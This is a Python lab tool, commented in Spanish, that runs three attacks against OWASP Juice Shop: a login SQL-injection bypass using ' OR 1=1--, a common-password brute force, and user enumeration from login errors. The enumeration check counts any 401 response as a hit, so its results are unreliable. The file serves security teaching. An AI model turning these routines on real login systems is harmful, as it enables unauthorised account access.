# Herramientas/attacker.py
# Ataques controlados y educativos contra OWASP Juice Shop
# IMPORTANTE: Solo usar en entornos de laboratorio autorizados

import logging
import requests

logger = logging.getLogger(__name__)

# Desactivar warnings de SSL (Juice Shop usa certificado autofirmado)
requests.packages.urllib3.disable_warnings()


class Attacker:
    """
    Demuestra tres ataques básicos contra OWASP Juice Shop.
    Todos los ataques son controlados y solo funcionan en el laboratorio.
    """

    # Usuarios comunes a probar en enumeración y fuerza bruta
    USUARIOS_COMUNES = ["admin@juice-sh.op", "user@juice-sh.op", "test@test.com"]
    PASSWORDS_COMUNES = ["admin123", "password", "123456", "letmein", "juice"]

    def __init__(self, ip, puerto=3000):
        self.base_url = f"http://{ip}:{puerto}"
        self.sesion = requests.Session()
        self.sesion.verify = False   # Ignorar errores SSL
        self.resultados = []         # Historial de ataques ejecutados

    # -----------------------------------------------------------------------
    # Ataque 1: SQL Injection en el login
    # -----------------------------------------------------------------------

    def sql_injection(self):
        """
        Intenta saltarse el login inyectando SQL en el campo email.
        Payload clásico: ' OR 1=1-- 
        Hace que la consulta SQL devuelva siempre verdadero.
        """
        url = f"{self.base_url}/rest/user/login"
        payload = {"email": "' OR 1=1--", "password": "cualquiera"}

        logger.info("Ejecutando SQL Injection en el login...")

        try:
            respuesta = self.sesion.post(url, json=payload, timeout=5)

            exito = respuesta.status_code == 200

            resultado = {
                "ataque": "SQL Injection",
                "payload": payload["email"],
                "estado": respuesta.status_code,
                "exito": exito,
                "detalle": "Login bypasseado correctamente" if exito else "Login rechazado",
            }

        except requests.exceptions.ConnectionError:
            resultado = {"ataque": "SQL Injection", "exito": False, "detalle": "Sin conexión con Juice Shop"}

        self.resultados.append(resultado)
        logger.info(f"SQL Injection → {'ÉXITO' if resultado['exito'] else 'FALLIDO'}")
        return resultado

    # -----------------------------------------------------------------------
    # Ataque 2: Fuerza bruta de contraseñas
    # -----------------------------------------------------------------------

    def fuerza_bruta(self, usuario=None):
        """
        Prueba contraseñas comunes contra un usuario hasta encontrar una válida.
        Para la demo usamos la lista corta PASSWORDS_COMUNES.
        """
        url = f"{self.base_url}/rest/user/login"
        objetivo = usuario or self.USUARIOS_COMUNES[0]

        logger.info(f"Iniciando fuerza bruta contra: {objetivo}")

        for password in self.PASSWORDS_COMUNES:
            try:
                respuesta = self.sesion.post(
                    url,
                    json={"email": objetivo, "password": password},
                    timeout=5,
                )

                if respuesta.status_code == 200:
                    resultado = {
                        "ataque": "Fuerza Bruta",
                        "usuario": objetivo,
                        "password": password,
                        "exito": True,
                        "detalle": f"Contraseña encontrada: {password}",
                    }
                    self.resultados.append(resultado)
                    logger.info(f"Fuerza bruta ÉXITO → {objetivo}:{password}")
                    return resultado

            except requests.exceptions.ConnectionError:
                break

        # Ninguna contraseña funcionó
        resultado = {"ataque": "Fuerza Bruta", "exito": False, "detalle": "Contraseña no encontrada en el diccionario"}
        self.resultados.append(resultado)
        return resultado

    # -----------------------------------------------------------------------
    # Ataque 3: Enumeración de usuarios
    # -----------------------------------------------------------------------

    def enumerar_usuarios(self):
        """
        Detecta qué usuarios existen probando emails conocidos.
        Juice Shop devuelve mensajes de error distintos si el usuario
        existe o no — eso permite enumerarlos.
        """
        url = f"{self.base_url}/rest/user/login"
        usuarios_encontrados = []

        logger.info("Enumerando usuarios existentes...")

        for email in self.USUARIOS_COMUNES:
            try:
                respuesta = self.sesion.post(
                    url,
                    json={"email": email, "password": "wrongpassword"},
                    timeout=5,
                )
                cuerpo = respuesta.text.lower()

                # Si el error menciona "password" el usuario SÍ existe
                # Si dice "invalid email" el usuario NO existe
                if "password" in cuerpo or respuesta.status_code == 401:
                    usuarios_encontrados.append(email)
                    logger.info(f"Usuario encontrado: {email}")

            except requests.exceptions.ConnectionError:
                break

        resultado = {
            "ataque": "Enumeración de Usuarios",
            "exito": len(usuarios_encontrados) > 0,
            "usuarios": usuarios_encontrados,
            "detalle": f"{len(usuarios_encontrados)} usuarios encontrados",
        }
        self.resultados.append(resultado)
        return resultado